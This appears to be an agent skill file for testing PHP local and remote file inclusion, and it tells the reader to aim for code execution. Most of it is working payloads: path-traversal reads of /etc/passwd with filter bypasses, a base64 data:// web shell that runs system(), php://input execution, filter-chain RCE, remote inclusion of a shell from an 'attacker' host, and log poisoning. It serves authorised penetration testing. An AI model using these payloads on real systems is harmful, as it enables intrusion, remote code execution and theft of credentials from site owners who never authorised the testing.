---
name: file-inclusion
description: "LFI/RFI testing. Use when a param feeds include()/require()/template loading (page=, file=, lang=, template=) in PHP-like apps — aim for code execution, not just file read."
metadata:
  user-invocable: "true"
---

# File Inclusion (LFI / RFI)

## Shortcut
If a param is included (not just read), confirm LFI with `../../../../etc/passwd`, then go for RCE: `php://filter` chain to read source, `data://`/`php://input` to execute, or log/session poisoning. If `allow_url_include=On`, use RFI (`?page=http://attacker/shell.txt`). On Windows with wrappers off, use an SMB UNC path.

## Detection
- `?page=../../../../etc/passwd` returns passwd content = LFI. PHP source rendered/blank where you expect code = include (vs raw read).
- `?page=php://filter/convert.base64-encode/resource=index.php` returns base64 = confirmed include of PHP wrappers.
- False positives: traversal that returns file bytes verbatim is path traversal (read-only), not inclusion. Inclusion *executes* PHP in the target file.

## Payloads
LFI:
```
?page=../../../../etc/passwd
?page=....//....//etc/passwd            # strip-once bypass
?page=../../../etc/passwd%00            # null byte (PHP < 5.3.4)
?page=%252e%252e%252fetc%252fpasswd     # double-encode
```
LFI -> RCE via wrappers:
```
php://filter/convert.base64-encode/resource=config.php          # read source
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+   # <?php system($_GET[c]);?>
php://input   (+ POST body: <?php system('id'); ?>)
# filter-chain RCE (no file upload):
php://filter/convert.iconv.<...chain...>/resource=/etc/passwd
```
RFI (needs allow_url_include):
```
?page=http://attacker/shell.txt
?page=\\10.0.0.1\share\shell.php        # Windows SMB when wrappers off
```

## Bypasses
- Path prefix forced: `?page=/var/www/images/../../../../etc/passwd`. Extension appended (`.php`): null byte or `php://filter`.
- `../` stripped once -> `....//`; truncation on very long paths (older PHP).

## Escalation & Impact
- RCE via: PHP wrappers (`data://`, filter-chain), log poisoning (inject PHP into `User-Agent` -> include `/var/log/apache2/access.log`), `/proc/self/environ`, PHP session files, or an uploaded file.
- Demonstrate RCE with `id`; LFI-only, show reading a secret (config/creds).

## Tools
- [LFImap](https://github.com/hansmach1ne/LFImap), [fimap](https://github.com/kurobeats/fimap), [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion
- https://highon.coffee/blog/lfi-cheat-sheet/
